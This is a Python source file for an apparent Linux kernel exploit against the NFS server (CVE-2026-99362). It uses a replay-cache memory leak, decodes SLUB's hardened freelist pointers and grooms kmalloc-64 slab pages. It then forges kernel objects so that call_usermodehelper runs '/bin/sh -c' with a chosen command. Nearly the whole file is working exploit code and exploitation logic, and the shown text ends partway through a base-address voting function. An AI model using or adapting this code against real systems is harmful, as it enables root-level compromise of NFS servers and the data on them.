#!/usr/bin/env python3
"""chain_leak.py -- LEAK-ONLY page-build protocol for CVE-2026-99362.

No oracle.  Every decision is taken from the 4096 bytes that ONE replay of an
armed slot returns.  `chain2.py` is imported read-only for constants and byte
helpers; nothing in it is modified.  `chain_fable.py` is the kcore-driven
version of the same end state -- this module replaces each of its /proc/kcore
reads by a replay.

WHY IT CAN WORK: THE SENSOR
---------------------------
The leak is a live direct-map read of [t+0x47, t+0x47+4096) where `t` is the
armed successor slot (nfsd4_replay_cache_entry -> xdr_encode_opaque_fixed(p,
slot->sl_data, sl_datalen=4096)).  Replaying is a pure read: seqid ==
sl_seqid takes the replay branch, so no cred is freed and nothing is stored
(30/30 measured, tail_emp.py mode arm).  One replay = 1 RPC = one observation
of the kernel heap.  With `t` at page offset 0xF60:

    blob[0 .. 89)      tail of t's own 96-byte slot object + the 64-byte slab
                       page slack (0xFA7..0x1000)      <- 25 + 64 bytes
    blob[89 .. 4096)   the NEXT PHYSICAL PAGE, whole: chunk c of that page is
                       blob[89+64c .. 89+64c+64)

Chunk grid: c in 0..62 (c=62 shows 39 of 64 bytes), 4007 bytes, B = 89.
That page -- "WP" -- is a kmalloc-64 slab page, and the whole protocol is:
change WP with ordinary kernel allocations (CREATE_SESSION -> alloc_conn,
OPEN -> kmemdup(owner,64), DESTROY of a vehicle -> kfree(cr_principal)), then
read WP again.

THE THREE FACTS THAT SHAPE THE DESIGN
-------------------------------------
D1  At t_off = 0xF60 the window starts at t+0x47 and the last slot object ends
    at 0xFC0, so NO slot record is ever visible.  Two consequences:
    (a) the armed slot's page offset is recovered from the *end of the record
        grid* instead (t_off = 0xF60 - 0x47 - offset_of_the_top_record); if no
        record is visible at all, t_off is 0xF60 -- that is how the 0xF60 slot
        is found blindly among the armed candidates;
    (b) vote V1 (slot.gi -> visible group_info) is unavailable by
        construction, so the absolute window base must come from a pointer
        that WP holds TO ITSELF.  Hence the "anchor" layer (L0b): a couple of
        conns of one session on two transports (V2, persistent) or a dead
        conn whose svc_xpt_user was list_del_init()ed (V4, bootstrap).  Without
        an anchor no leak has a base and NOTHING may be freed (I4).
D2  kmalloc-64 is SLAB_FREELIST_HARDENED, so every free chunk stores
    next ^ s->random ^ swab(addr+0x20).  Three consecutive frees at known
    addresses give s->random twice; when the two derivations agree, the whole
    free chain of WP is decodable.  That turns "freed" from a heuristic into a
    proof, predicts the exact allocation order after A/S/T, and identifies the
    page's freelist head (which can be used as a landing pad with no kfree).
D3  OPEN is harmless, kfree is fatal.  An OPEN can only land on a chunk SLUB
    already considers free, so a wrong "open" decision costs RPCs; a wrong
    kfree is an arbitrary free (I4) or a double free (mm/slub.c:305).  Every
    action in this module is therefore chosen with that asymmetry: kfree needs
    a positive identification of an object we own, OPEN needs only the absence
    of a live object.

LAYERS (in code order)
----------------------
    L1  blob -> PageModel          PageModel, parse_prefix, vote_base
    L2  the 64-byte classifier     classify, gi_scan, gi_kind, conn_facts,
                                   freepointer_evidence, quiet, Magic
    L0b the anchor (runs first)    AnchorSM      (WP self-pointer, else no base)
    L3  step 2: conn landing       Landing       (free G / adopt / close)
    L4  step 3: reclaim            ReclaimSM     (per-position, watched)
    L5  trust                      trust_diff, page_identity, LeakAbort
    L6  layouts + names            name_A, name_S, name_T, Names

INVARIANTS (violating one wedges the box; it does not merely fail)
------------------------------------------------------------------
 I1  V (the victim session) is never destroyed and no *store* (seqid ==
     sl_seqid+1) is ever sent to one of its slots after arming: a store frees
     the slot's old cred, and on the armed successor that is
     put_group_info(0xfffffe0000000008) -> #PF (destroy_claude.py:186-215).
     The replay seqid is COMPUTED (u32le of the arm reply body at +25), never
     guessed from a candidate list -- a candidate that happens to be seqid+1
     would be a store.
 I2  cr_group_info in a free-path tag is 0: put_group_info() does a lock decl
     on the read-only IDT page (lab/README.md:175-183).
 I3  After kfree of a live conn its xprt is a grenade: closing the socket runs
     __list_del_entry_valid() on the SLUB freepointer (DEBUG_LIST -> ud2).  A
     live conn is only ever freed in the same compound that reallocates it.
 I4  No chunk is freed before the window base is known (cr_principal is an
     unconditional kfree) and before the chunk is positively identified as an
     object we own by THIS leak (I7).
 I5  A *writer* slot is never at page offset 0xF60: the 100-byte arm copy
     starts at w+0x47, so w = 0xF60 would write 12 bytes into WP.
 I6  After the arm, the only request naming V is a replay with seqid ==
     sl_seqid.  Marks and stores are over.
 I7  Every kfree is justified by the current leak's classification, never by
     memory of an earlier leak.
 I8  A leak without a base vote is not evidence of anything (I4) and a leak
     whose arm echo or record grid moved is not the page we think it is.

Usage
-----
  python3 chain_leak.py --selftest        # offline: 169 checks, no socket
  python3 chain_leak.py --spec            # the ordered algorithm + RPC budget
  python3 chain_leak.py --parse blob.bin [--t-off 0xf60]
"""

import argparse
import os
import random
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import chain2 as C2                                    # noqa: E402  (read-only)

# ---------------------------------------------------------------------------
# Constants.  [M] = must be re-measured on the lab; see --spec.
# ---------------------------------------------------------------------------
NGIDS = 14                       # gids per bait group_info (`lab/README.md:216`)
NB = 42                          # slots per kmalloc-96 page (`inst1-perm-tables.txt`)
KM64 = 0x40                      # kmalloc-64 object size
NCHUNK = 64                      # objects per kmalloc-64 page
SLOT_STRIDE = 0x60               # kmalloc-96 object stride
SL_CRED, SL_DATALEN, SL_OPCNT, SL_FLAGS, SL_DATA = 0x08, 0x40, 0x44, 0x46, 0x47
SLOT_SIZE = 0x48                 # sizeof(struct nfsd4_slot), object is 0x60
SVC_CRED_SIZE = 0x38

CR_UID, CR_GID, CR_GROUP_INFO, CR_FLAVOR = 0x00, 0x04, 0x08, 0x10
CR_PRINCIPAL = 0x20

CN_PERS, CN_PERS_PREV, CN_XPRT = 0x00, 0x08, 0x10
CN_NX, CN_PR, CN_CB, CN_SES, CN_FLAGS = 0x18, 0x20, 0x28, 0x30, 0x38
CN_SIZE = 0x40
C64_FREEPTR = 0x20               # measured, `inst2-reclaim.log:58`
XPT_USERS_OFF = 0x1E0            # measured; header math says 0x1d8  [M]
SE_CONNS_OFF = 0x98

SIM_WORK, SIM_PATH, SIM_ARGV, SIM_ENVP = 0x00, 0x28, 0x30, 0x38
SIM_WAIT, SIM_RETVAL = 0x40, 0x44
SIM_COMPLETE = 0x20

ARM_OFF = 0xF60                  # page offset of the armed successor
W_MOD = (ARM_OFF + SL_DATA) & 0xFFF          # 0xFA7  <- window base mod 4 KiB
B_ARM = 0x1000 - W_MOD                       # 89  <- next page starts here
PREFIX_LEN = B_ARM                           # bytes of the slot page visible
ARM_COPY = 100                   # bytes the arm store copies, from w+0x47
# relative to the successor t = w+0x60: the copy covers t-25 .. t+0x4a, i.e.
# t's whole header plus sl_data[0..3].  It never reaches the chunk after t.
ARM_LAST = SL_DATA + ARM_COPY - SLOT_STRIDE - 1     # 0x4a
N_VIS_FULL = (4096 - B_ARM) // KM64          # 62 fully visible chunks
PARTIAL_LEN = (4096 - B_ARM) % KM64          # 39 bytes of chunk 62 visible

KTEXT = C2.KTEXT
MODLO, MODHI = C2.MODLO, C2.MODHI            # 0xffffffffc0000000..d0000000 [M]
HLO, HHI = C2.HLO, C2.HHI
GROUP_INFO = C2.GROUP_INFO                   # 0xfffffe0000000008
POISON1, POISON2 = C2.POISON1, C2.POISON2
UID0 = 5000                                  # victim uid base (uid = UID0+idx)
GID0 = 100                                   # legacy arithmetic bait base

FLAG_ARMED = 0x0E
E_BADSESSION = 10052
E_MISORDERED = 10063
E_CONN_NOT_BOUND = 10067
E_FALSE_RETRY = 10076
E_REPLAY_CACHE = 10002           # nfserr_replay_cache: the armed slot's status

# --- budgets (each row is argued in --spec) --------------------------------
MAX_ARM_TRIES = 40               # candidate successors we may arm (1/42 per slot)
MAX_SOCKETS = 8                  # CREATE_SESSION(1) sockets per landing attempt
MAX_LAND = 4                     # landing attempts (= distinct G we may free)
MAX_OPEN_A = 130                 # layout_A names until A turns (K <= 126 measured)
MAX_OPEN_ST = 48                 # names for S resp. T once A has landed
MAX_STEPS = {"A": 140, "S": 60, "T": 60}   # steps per position (K <= 126)
MAX_REPAIR = 4                   # forged re-frees per position
K_MAX = 126                      # measured "first OPEN index that hits our page"
LEASE_S = 90                     # nfsd client lease (`nfsd4_laundry` period/2)
KEEPALIVE_S = 30                 # carrier SEQUENCE keeps the client's lease
ARM_STATUSES = (0, E_CONN_NOT_BOUND)


# ---------------------------------------------------------------------------
# byte helpers (LE = native storage order of the kernel structs)
# ---------------------------------------------------------------------------
def u32le(b, o):
    return None if o < 0 or o + 4 > len(b) else struct.unpack_from("<I", b, o)[0]


def u64le(b, o):
    return None if o < 0 or o + 8 > len(b) else struct.unpack_from("<Q", b, o)[0]


def u16le(b, o):
    return None if o < 0 or o + 2 > len(b) else struct.unpack_from("<H", b, o)[0]


def swab(x):
    return int.from_bytes((x & 0xFFFFFFFFFFFFFFFF).to_bytes(8, "little"), "big")


def canon(p):
    return p is not None and HLO <= p < HHI


def in_mod(p, lo=MODLO, hi=MODHI):
    return p is not None and lo <= p < hi


def a64(p):
    return "None" if p is None else "%#x" % p


class LeakAbort(Exception):
    """A trust gate failed.  The only legal reaction is PARK, never free."""

    def __init__(self, code, why):
        Exception.__init__(self, "%s: %s" % (code, why))
        self.code = code
        self.why = why


# ---------------------------------------------------------------------------
# L1 helpers: the three numbers that must never be guessed
# ---------------------------------------------------------------------------
PROBE_HIT = E_FALSE_RETRY        # 10076: the probe landed on a marked slot


def probe_hit(status):
    """Discovery probe result: 10076 = marked (so Succ(w) = that slot),
    10063 = clean.  A replay mismatch stores nothing, so probing is
    idempotent (`aimed_inst1.py:398`)."""
    return status == PROBE_HIT


def arm_ok_status(status):
    """Both arm replies are usable: a clean reply and 10067 both leave
    sl_status = nfserr_replay_cache once the 42-byte short tag lands
    (`tail_emp.py:315-340`)."""
    return status in ARM_STATUSES


def arm_forged_seqid(reply_body):
    """sl_seqid the arm wrote into the successor, read off the arm's own reply.

    The cached reply prefix lands at t+0, and its bytes 25..28 become
    sl_seqid.  Computing it from the reply we hold is exact; *guessing* it is
    fatal, because seqid == sl_seqid+1 is a STORE and a store on the armed slot
    is free_svc_cred -> put_group_info(GROUP_INFO) -> #PF (I1).
    """
    v = u32le(reply_body, 25)
    if v is None:
        raise ValueError("arm reply body too short")
    return v


# I5: the arm copy starts at w+0x47 and is 100 bytes.  It reaches exactly
# t+0x4a of the successor, so it must never be aimed at the *last* object of
# the page (a writer at 0xF60 would spill 12 bytes into WP), and it must not
# reach the object after the successor either.
assert 0 <= ARM_LAST < SLOT_STRIDE, "arm copy crosses the chunk boundary"


# ---------------------------------------------------------------------------
# L4 helper: everything the close will read, decided from one leak
# ---------------------------------------------------------------------------
def trigger_preflight(a, s, t, t_addr, xp, cumh, cmd, sh):
    """(name, ok) for every field the close will read, from one leak.

    `a`, `s`, `t` are the three chunks as they appear in the blob.  The window
    is u = A+0x18 (the svc_xpt_user), so sub_info = A+0x18 and
    S = A+0x40 = sub_info+0x28; every sub_info field is therefore at
    S + (off - SIM_PATH).
    """
    head = xp + XPT_USERS_OFF

    def sf(off):                       # sub_info field, read through S
        return u64le(s, off - SIM_PATH)

    out = [
        ("A.u.list.next == &xpt->xpt_users", u64le(a, CN_NX) == head),
        ("A.u.list.prev == &xpt->xpt_users", u64le(a, CN_PR) == head),
        ("A.callback == call_usermodehelper_exec_work",
         u64le(a, CN_CB) == cumh),
        ("A.complete (cn_flags) == NULL", u64le(a, CN_FLAGS) == 0),
        ("A.cn_xprt == xp", u64le(a, CN_XPRT) == xp),
        ("S.path == /bin/sh", sf(SIM_PATH) == sh),
        ("S.argv == T", sf(SIM_ARGV) == t_addr),
        ("S.envp == T+0x18 (a NULL)", sf(SIM_ENVP) == t_addr + 0x18),
        ("S.wait == UMH_NO_WAIT", sf(SIM_WAIT) == 0),
        ("S.init == NULL", sf(0x48) == 0),
        ("S.cleanup == NULL", sf(0x50) == 0),
        ("S.data == NULL", sf(0x58) == 0),
        ("T.argv[0] == /bin/sh", u64le(t, 0x00) == sh),
        ("T.argv[1] == T+0x20", u64le(t, 0x08) == t_addr + 0x20),
        ("T.argv[2] == T+0x24", u64le(t, 0x10) == t_addr + 0x24),
        ("T.argv[3] == NULL", u64le(t, 0x18) == 0),
        ("T[0x20:0x23] == '-c\\0'", t[0x20:0x23] == b"-c\x00"),
        ("T[0x24:] == cmd", t[0x24:0x24 + len(cmd)] == cmd),
        ("T cmd NUL terminated", t[0x24 + len(cmd):0x25 + len(cmd)] == b"\x00"),
    ]
    return out


# ---------------------------------------------------------------------------
# L2a. the group_info magic set
# ---------------------------------------------------------------------------
class Magic:
    """42 gid tuples, one per victim slot index.

    `chain2.gi_index()` recognises the bait by an arithmetic progression
    gid = GID0 + 14*i + k.  That is ambiguous in two ways the leak-only
    protocol cannot tolerate:
      * a *freed* 14-gid group_info keeps gids[0..5] and gids[8..13]; only
        gids[6..7] are overwritten by the SLUB freepointer at +0x20.  With an
        AP you can reconstruct i from either half, which is what we want --
        but a *foreign* group_info (e.g. mountd-managed, or a real user's
        14 groups) can coincidentally sit on the same AP.
      * a stored copy of a cred keeps the same gid array, so a *stale copy*
        looks live.
    A per-run random 14-tuple makes both impossible: the chance that a foreign
    group_info reproduces 14 random u32s is 2^-448.  The index is recovered by
    table lookup instead of arithmetic.
    """

    SPAN = (0x0100_0000, 0x7FFF_0000)      # avoid 0..255 and the top byte

    def __init__(self, seed=None):
        rnd = random.Random(seed if seed is not None else 0xC0FFEE)
        self.sets = []
        lo, hi = self.SPAN
        for i in range(NB):
            self.sets.append(tuple(rnd.randrange(lo, hi) for _ in range(NGIDS)))
        # full-match table and a "freepointer clobbered gids[6..7]" table
        self.full = {s: i for i, s in enumerate(self.sets)}
        self.dead = {}
        for i, s in enumerate(self.sets):
            key = tuple(s[k] for k in range(NGIDS) if k not in (6, 7))
            self.dead.setdefault(key, []).append(i)

    def index(self, gids):
        return self.full.get(tuple(gids))

    def index_dead(self, gids):
        key = tuple(gids[k] for k in range(NGIDS) if k not in (6, 7))
        return self.dead.get(key, [])

    def as_cred(self, i):
        """(uid, gid_list, machine_name_len_ok) for slot i's prime."""
        return UID0 + i, list(self.sets[i])


def legacy_magic(seed=None):
    """The AP bait of `chain2.UID0/NGIDS/GID0` (compatibility mode)."""
    m = Magic.__new__(Magic)
    m.sets = [tuple(GID0 + NGIDS * i + k for k in range(NGIDS)) for i in range(NB)]
    m.full = {s: i for i, s in enumerate(m.sets)}
    m.dead = {}
    for i, s in enumerate(m.sets):
        key = tuple(s[k] for k in range(NGIDS) if k not in (6, 7))
        m.dead.setdefault(key, []).append(i)
    return m


# ---------------------------------------------------------------------------
# L2b. per-chunk predicates.  These are the *only* places that decide.
# ---------------------------------------------------------------------------
def gi_scan(chunk):
    """group_info at chunk[0:64] -> dict|None.

    struct group_info { atomic_t usage; int ngroups; gid_t gid[0]; }
    usage@0x00, ngroups@0x04, gid[k]@0x08+4k.  14 gids => 0x40 bytes exactly,
    so the chunk is fully consumed by the object (no slack, no cross-talk).
    """
    if len(chunk) < KM64:
        return None
    usage, ng = u32le(chunk, 0), u32le(chunk, 4)
    if ng != NGIDS or usage > 0x10000:
        return None
    gids = tuple(u32le(chunk, 8 + 4 * k) for k in range(NGIDS))
    return dict(usage=usage, ngroups=ng, gids=gids)


def gi_kind(chunk, magic):
    """('ours'|'shared'|'dead'|'foreign', idx|None, info)."""
    g = gi_scan(chunk)
    if g is None:
        return "not_gi", None, None
    if g["usage"] == 0:
        # put_group_info() kfree'd it (usage 1 -> 0) or it was never used
        idx = magic.index_dead(g["gids"])
        return ("dead" if idx else "foreign"), (idx[0] if idx else None), g
    idx = magic.index(g["gids"])
    if idx is not None:
        return ("ours" if g["usage"] == 1 else "shared"), idx, g
    idx = magic.index_dead(g["gids"])
    if idx:
        # full magic set unreachable but 12 of 14 gids match => the freepointer
        # at +0x20 clobbered gids[6..7] => freed by kfree(), usage untouched
        return "dead", idx[0], g
    return "foreign", None, g


def conn_facts(chunk, addr=None, mod=(MODLO, MODHI)):
    """struct nfsd4_conn at chunk[0:64] -> dict|None (see chain2.py:43-52)."""
    if len(chunk) < KM64:
        return None
    cb, xp, ses = u64le(chunk, CN_CB), u64le(chunk, CN_XPRT), u64le(chunk, CN_SES)
    if not in_mod(cb, *mod) or not canon(xp) or not canon(ses):
        return None
    fl = u32le(chunk, CN_FLAGS)
    if fl is None or fl > 3:
        return None
    nx, pr = u64le(chunk, CN_NX), u64le(chunk, CN_PR)
    d = dict(cb=cb, xp=xp, ses=ses, flags=fl, nx=nx, pr=pr,
             pers=u64le(chunk, CN_PERS), persp=u64le(chunk, CN_PERS_PREV),
             head=xp + XPT_USERS_OFF, se_conns=ses + SE_CONNS_OFF)
    d["links_canon"] = canon(nx) and canon(pr)
    d["singleton"] = d["links_canon"] and nx == pr == d["head"]
    d["selflink"] = addr is not None and canon(nx) and nx == addr + CN_NX
    d["pers_self"] = d["pers"] == d["persp"] == d["se_conns"]
    return d


def quiet(chunk):
    """True when nothing but the freepointer word distinguishes the chunk.

    A chunk that kfree()'d keeps its old payload except at +0x20.  A chunk
    that was never allocated (INIT_ON_ALLOC zeroes on alloc, not on free) is
    all zero.  Either way: 0x00..0x20 and 0x28..0x40 carry no live shape.
    """
    return not any(chunk[:C64_FREEPTR]) and not any(chunk[0x28:KM64])


def freepointer_evidence(chunk, addr, rnd=None):
    """Is chunk[0x20:0x28] a SLUB freepointer?

    SLAB_FREELIST_HARDENED stores  next ^ s->random ^ swab(addr + 0x20).
    * `rnd` known  -> decode and accept only a canonical, 0x40-aligned `next`
      (or NULL for the list tail): that is proof.
    * `rnd` unknown -> the stored qword must at least be *implausible* as a
      live field: for a conn that is u.list.prev, for a group_info gids[6..7],
      for a name ASCII.  A non-canonical value there is the marker.
    Returns dict(free=True/False, how=..., next=...).
    """
    v = u64le(chunk, C64_FREEPTR)
    if v is None:
        return dict(free=False, how="short")
    if addr is None:
        # pre-vote pass: without the chunk address the hardening mask cannot
        # be removed, so only the "implausible as a live field" test remains
        return dict(free=not canon(v), how="unaddressed", next=None)
    if rnd is not None:
        nxt = v ^ rnd ^ swab(addr + C64_FREEPTR)
        ok = (nxt == 0) or (canon(nxt) and nxt % KM64 == 0)
        return dict(free=bool(ok), how="decoded", next=nxt or None)
    if not canon(v):
        return dict(free=True, how="noncanonical", next=None)
    return dict(free=False, how="canonical", next=None)


def derive_random(win, freed_in_order):
    """s->random of kmalloc-64 from >=2 consecutive frees of known addresses.

    `freed_in_order` = [a, b, c] as kfree()d (a last).  stored(a) encodes b,
    stored(b) encodes c, so two independent derivations must agree
    (`chain_fable.py:1050-1075` measured match=True).
    """
    out = []
    for x, y in zip(freed_in_order, freed_in_order[1:]):
        v = win.raw(x)
        if v is None:
            return None, out
        out.append(u64le(v, C64_FREEPTR) ^ y ^ swab(x + C64_FREEPTR))
    if len(out) < 2 or any(x != out[0] for x in out):
        return None, out
    return out[0], out


# ---------------------------------------------------------------------------
# L1. the page model
# ---------------------------------------------------------------------------
class Ctx:
    """Everything the classifier needs that is not in the blob."""

    def __init__(self, magic=None, names=None, mod=(MODLO, MODHI), uid0=UID0,
                 nslots=NB, ours_xp=(), rnd=None):
        self.magic = magic or Magic()
        self.names = dict(names or {})     # 64-byte payload -> kind ('A'/'S'/'T')
        self.mod = mod
        self.uid0 = uid0
        self.nslots = nslots
        self.ours_xp = set(ours_xp)        # xprt addresses of *our* sockets
        self.ours_ses = set()              # session ids (addresses) of ours
        self.rnd = rnd                     # s->random, once derived (D2)

    def name_kind(self, chunk):
        """('live'|'free', kind)|None.  A name chunk is kmemdup(owner,64)."""
        if len(chunk) < KM64:
            return None
        k = self.names.get(bytes(chunk))
        if k:
            return "live", k
        # a freed name keeps 0x00..0x20 and 0x28..0x40, freepointer at 0x20
        for pay, kind in self.names.items():
            if pay[:C64_FREEPTR] == chunk[:C64_FREEPTR] and \
                    pay[0x28:] == chunk[0x28:]:
                return "free", kind
        return None


class Chunk:
    __slots__ = ("c", "off", "addr", "raw", "kind", "info")

    def __init__(self, c, off, addr, raw, kind, info):
        self.c, self.off, self.addr, self.raw = c, off, addr, raw
        self.kind, self.info = kind, info

    def __repr__(self):
        return "<chunk %d %s %s>" % (self.c, self.kind, a64(self.addr))


def classify(chunk, addr, ctx):
    """The classification lattice.  First match wins; the order is the one
    argued in --spec, and every "dead" class also carries the freepointer
    evidence so the caller can tell "already free" from "reused"."""
    if len(chunk) < KM64:
        return "unreadable", dict(short=len(chunk))
    nk = ctx.name_kind(chunk)
    cf = conn_facts(chunk, addr, ctx.mod)
    gk, gidx, ginfo = gi_kind(chunk, ctx.magic)
    fp = freepointer_evidence(chunk, addr, ctx.rnd)
    if nk and nk[0] == "live":
        return "name_live", dict(kind=nk[1])
    if cf and cf["singleton"]:
        ours = cf["xp"] in ctx.ours_xp
        return ("conn_ours" if ours else "conn_foreign"), cf
    if cf and cf["links_canon"]:
        return "conn_live", cf
    if gk == "ours":
        return "ours_gi", dict(gi=ginfo, idx=gidx)
    if gk == "shared":
        return "ours_gi_shared", dict(gi=ginfo, idx=gidx)
    if nk and nk[0] == "free":
        return "name_free", dict(kind=nk[1], fp=fp)
    if cf and not cf["links_canon"]:
        cf = dict(cf, fp=fp)
        return "conn_dead", cf
    if gk == "dead":
        return "gi_dead", dict(gi=ginfo, idx=gidx, fp=fp)
    if fp["free"] and (fp["how"] == "decoded" or quiet(chunk)):
        return "freed", fp
    if cf:
        return "conn_live", cf
    # +0x20 looks like a freepointer but the rest is an unknown live shape:
    # the honest answer is "foreign" -- never free it.
    return "foreign", dict(first=chunk[:8].hex(), fp=fp["how"])


def parse_prefix(blob, ctx):
    """Slot records visible in the slot-page part of the window.

    The kmalloc-96 page has 42 objects at 0x60*k, the last at 0xF60, so the
    visible records form a 0x60 grid that ENDS at 0xF60.  That end is what
    makes the armed slot's page offset recoverable without an oracle:

        t_off = (0xF60 - SL_DATA) - o_top ,  o_top = blob offset of the record
                                              at page offset 0xF60

    If no record is visible at all, t_off = 0xF60 (the only offset at which
    the whole prefix is page slack).
    """
    recs, t_hint = [], 0
    for o in range(0, 0x1000):
        if o + SLOT_SIZE > len(blob):
            break

        uid = u32le(blob, o + SL_CRED + CR_UID)
        if uid is None or not (ctx.uid0 <= uid < ctx.uid0 + ctx.nslots):
            continue
        gid = u32le(blob, o + SL_CRED + CR_GID)
        fl = u32le(blob, o + SL_CRED + CR_FLAVOR)
        gi = u64le(blob, o + SL_CRED + CR_GROUP_INFO)
        if gid != 0 or fl not in (0, 1):
            continue
        if not canon(gi):
            continue
        if u64le(blob, o + SL_CRED + CR_PRINCIPAL) not in (0,):
            # a primed cred has cr_principal = strdup(machine name) != 0;
            # accept it (it is a heap pointer) but never require it
            pass
        seqid = u32le(blob, o)
        datalen = u32le(blob, o + SL_DATALEN)
        flags = blob[o + SL_FLAGS] if o + SL_FLAGS < len(blob) else 0
        if datalen is None or datalen > 0x2000:
            continue
        if flags & ~0x1F:
            continue
        recs.append(dict(o=o, idx=uid - ctx.uid0, gi=gi, seqid=seqid,
                         status=u32le(blob, o + 4), datalen=datalen,
                         opcnt=u16le(blob, o + SL_OPCNT), flags=flags))
    recs.sort(key=lambda r: r["o"])
    if not recs:
        return recs, ARM_OFF, B_ARM          # the 0xF60 signature
    o_top = recs[-1]["o"]
    t_off = (0xF60 - SL_DATA) - o_top
    grid_ok = (t_off % SLOT_STRIDE == 0 and 0 <= t_off <= 0xF60)
    for r in recs:
        if (t_off + SL_DATA + r["o"]) % SLOT_STRIDE:
            grid_ok = False
    if not grid_ok:
        return recs, None, None
    B = 0x1000 - (t_off + SL_DATA)
    if any(r["o"] + SLOT_SIZE > B for r in recs):
        # a slot-shaped record inside WP: the two 0x60 grids cannot both be
        # right, so the prefix is not the page we think it is
        return recs, None, None
    return recs, t_off, B


class PageModel:
    """One leak, decoded: window base vote + 63 classified chips + ledger."""

    def __init__(self, blob, ctx, arm=None):
        self.blob = blob
        self.ctx = ctx
        self.arm = arm or {}
        self.errors = []
        self.recs, self.t_off, self.B = parse_prefix(blob, ctx)
        self.base = None
        self.votes = []
        self.rejects = []
        self.chunks = {}
        self._check_arm()
        if self.errors:
            return
        if self.t_off is None:
            self.errors.append(("grid", "slot records off the 0x60 grid"))
            return
        # first pass: content only, no absolute address.  The anchor layer has
        # to see the chunks *before* a base exists (that is what it is for).
        self._build_chunks()
        self.base, self.votes, self.rejects = vote_base(self, ctx)
        if self.base is not None:
            self._build_chunks()          # now with addresses: self-links decode

    # -- validity ------------------------------------------------------
    def _check_arm(self):
        """Did the reply really come from the armed slot at the known offset?"""
        if len(self.blob) != 4096:
            self.errors.append(("short", "blob is %d bytes" % len(self.blob)))
            return
        if self.arm.get("tail4") is not None:
            if bytes(self.blob[0:4]) != bytes(self.arm["tail4"]):
                self.errors.append(("echo", "blob[0:4]=%s != arm tail4=%s"
                                    % (self.blob[0:4].hex(),
                                       bytes(self.arm["tail4"]).hex())))
        if self.arm.get("seqid") is not None and self.t_off == ARM_OFF:
            # t+0x47..+0x4a hold payload[96..99]; t's sl_seqid was forged by
            # payload[25..28] and is only visible if a record is (it never is
            # at 0xF60) -- so this check only applies to the general arm.
            pass
        if self.arm.get("t_off") is not None and self.t_off != self.arm["t_off"]:
            self.errors.append(("moved", "t_off %s != armed %s"
                                % (self.t_off, self.arm["t_off"])))

    @property
    def ok(self):
        return not self.errors and self.base is not None

    # -- geometry ------------------------------------------------------
    def page(self):
        return self.base + self.B

    def raw(self, addr):
        if self.base is None:
            return None
        o = addr - self.base
        if 0 <= o and o + KM64 <= len(self.blob):
            return self.blob[o:o + KM64]
        # 64-byte chunk that has to live inside WP
        return None

    def _build_chunks(self):
        for c in range(NCHUNK):
            off = self.B + KM64 * c
            if off >= len(self.blob):
                break
            raw = self.blob[off:off + KM64]
            addr = None if self.base is None else self.base + off
            kind, info = classify(raw, addr, self.ctx)
            if len(raw) < KM64 and kind != "unreadable":
                kind = "partial"
            self.chunks[c] = Chunk(c, off, addr, raw, kind, info)

    # -- lookups -------------------------------------------------------
    def chunk_of(self, addr):
        for ch in self.chunks.values():
            if ch.addr == addr:
                return ch
        return None

    def at(self, c):
        return self.chunks.get(c)

    def by_kind(self, *kinds):
        return [ch for ch in self.chunks.values() if ch.kind in kinds]

    def free_head(self):
        """Chunk at the head of WP's freelist, once s->random is known.

        The head is the only free chunk nobody's freepointer points at.  With
        `ctx.rnd` set this is exact; without it we return None (and the pad
        must come from a live group_info we own).
        """
        if self.ctx.rnd is None or not self.chunks:
            return None
        free, pointed = [], set()
        for c, ch in self.chunks.items():
            if ch.kind not in ("freed", "gi_dead", "name_free", "conn_dead"):
                continue
            fp = (ch.info or {}).get("fp") or {}
            if not fp.get("free") or fp.get("how") != "decoded":
                continue
            free.append(c)
            if fp.get("next") is not None:
                other = self.chunk_of(fp["next"])
                if other is not None:
                    pointed.add(other.c)
        heads = [c for c in free if c not in pointed]
        if len(heads) != 1:
            return None
        return heads[0]

    def run_of(self, n=3, need="ours_gi"):
        """Ascending runs of n consecutive chunks of the given kind."""
        out = []
        for c in range(0, NCHUNK - n + 1):
            if all(self.chunks.get(c + k) and self.chunks[c + k].kind == need
                   for k in range(n)):
                out.append([c + k for k in range(n)])
        return out


def vote_base(win, ctx):
    """Absolute address of blob[0].  Four independent vote sources.

    Every source is filtered by the arm's own arithmetic:
        base & 0xFFF == t_off + 0x47        (the arm landed where we claimed)
        (base + B) % 0x1000 == 0            (WP is a page)
        chunk addresses 64-byte aligned     (kmalloc-64 grid)
    A random pointer surviving all three is a 1-in-4096 event, so one vote is
    enough when it is *two-way* (the target's own link points back); a
    single-ended vote needs a second agreeing vote.
    """
    if win.t_off is None or win.B is None:
        return None, [], [("no_t_off", win.t_off)]
    votes, rejects = {}, []
    wmod = (win.t_off + SL_DATA) & 0xFFF

    def offer(base, src, weight, why):
        if base is None:
            return
        if (base & 0xFFF) != wmod:
            rejects.append((src, "base&0xfff=%#x != %#x" % (base & 0xFFF, wmod)))
            return
        if (base + win.B) & 0xFFF:
            rejects.append((src, "wp not page aligned"))
            return
        if (base + win.B) % KM64:
            rejects.append((src, "wp not on the 64-byte grid"))
            return
        votes.setdefault(base, []).append((src, weight, why))

    # ---- V1: a visible slot record's cr_group_info is a pointer to a chunk
    #          that is itself visible (the group_info's gids encode the slot
    #          index, so the pairing is unambiguous).
    for r in win.recs:
        if not canon(r["gi"]):
            continue
        for o in range(win.B, len(win.blob) - KM64 + 1, 1):
            k, idx, _ = gi_kind(win.blob[o:o + KM64], ctx.magic)
            if k in ("ours", "shared", "dead") and idx == r["idx"]:
                # two independent coincidences: the pointer arithmetic lands on
                # the arm's modulo AND the chunk's gid set names the slot that
                # pointed here.  A "dead" chunk (freed gi) is weaker by 1.
                offer(r["gi"] - o, "V1/slot%d" % r["idx"], 2 if k != "dead" else 1,
                      "gi visible at +%#x" % o)
    # ---- V2: two conns of one session, cn_persession links
    conns = []
    for c in range(NCHUNK):
        off = win.B + KM64 * c
        raw = win.blob[off:off + KM64]
        if len(raw) < KM64:
            continue
        cf = conn_facts(raw, None, ctx.mod)
        if cf:
            conns.append((c, off, cf, raw))
    for c1, o1, f1, r1 in conns:
        for c2, o2, f2, r2 in conns:
            if c1 == c2:
                continue
            # f1.pers points at f2's chunk, and f2.persp points back at f1
            if canon(f1["pers"]) and f1["pers"] != f1["se_conns"]:
                base = f1["pers"] - o2
                back = u64le(r2, CN_PERS_PREV)
                offer(base, "V2/pers%d>%d" % (c1, c2),
                      2 if back == base + o1 else 1,
                      "cn_persession pair")
            # xpt_users: u = chunk+0x18
            if canon(f1["nx"]) and f1["nx"] != f1["head"]:
                back = u64le(r2, CN_PR)
